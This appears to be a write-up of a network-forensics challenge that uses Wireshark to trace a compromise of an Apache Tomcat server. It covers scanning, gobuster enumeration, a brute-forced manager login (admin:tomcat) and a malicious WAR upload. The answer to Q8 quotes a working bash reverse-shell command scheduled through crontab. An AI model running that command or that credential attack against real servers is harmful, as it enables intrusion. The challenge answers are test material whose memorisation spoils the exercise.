- Tags: #wireshark  #ipinfo
---
## Scenario

> The SOC team has identified suspicious activity on a web server within the company's intranet. To better understand the situation, they have captured network traffic for analysis. The PCAP file may contain evidence of malicious activities that led to the compromise of the Apache Tomcat web server. Your task is to analyze the PCAP file to understand the scope of the attack.

## Questions & Answers

Q1: Given the suspicious activity detected on the web server, the PCAP file reveals a series of requests across various ports, indicating potential scanning behavior. Can you identify the source IP address responsible for initiating these requests on our server?

Answer: 14.0.0.120

- On Conversations:

![](../../../zimage/Pasted%20image%2020250723094728.png)

Q2: Based on the identified IP address associated with the attacker, can you identify the country from which the attacker's activities originated?

Answer: China

Q3: From the PCAP file, multiple open ports were detected as a result of the attacker's active scan. Which of these ports provides access to the web server admin panel?

Answer: 8080

![](../../../zimage/Pasted%20image%2020250723104823.png)

Q4: Following the discovery of open ports on our server, it appears that the attacker attempted to enumerate and uncover directories and files on our web server. Which tools can you identify from the analysis that assisted the attacker in this enumeration process?

Answer: gobuster

![](../../../zimage/Pasted%20image%2020250723105524.png)

Q5: After the effort to enumerate directories on our web server, the attacker made numerous requests to identify administrative interfaces. Which specific directory related to the admin panel did the attacker uncover?

Answer: /manager

```
(http.response.code==200 or http.response.code==302)
```

![](../../../zimage/Pasted%20image%2020250723112950.png)

Q6: After accessing the admin panel, the attacker tried to brute-force the login credentials. Can you determine the correct username and password that the attacker successfully used for login?

Answer: admin:tomcat

```
http.request.method==POST
```

```
tcp.stream eq 9460
```

![](../../../zimage/Pasted%20image%2020250723125352.png)

```
Authorization: Basic YWRtaW46dG9tY2F0
```

- Decode Base64: `admin:tomcat`

Q7: Once inside the admin panel, the attacker attempted to upload a file with the intent of establishing a reverse shell. Can you identify the name of this malicious file from the captured data?

Answer: JXQOZY.war

- According to the question above, attack post a `filename="JXQOZY.war"` on form-data.

Q8: After successfully establishing a reverse shell on our server, the attacker aimed to ensure persistence on the compromised machine. From the analysis, can you determine the specific command they are scheduled to run to maintain their presence?

Answer: `/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'`

- Use crontab to maintain presence.

![](../../../zimage/Pasted%20image%2020250723124224.png)

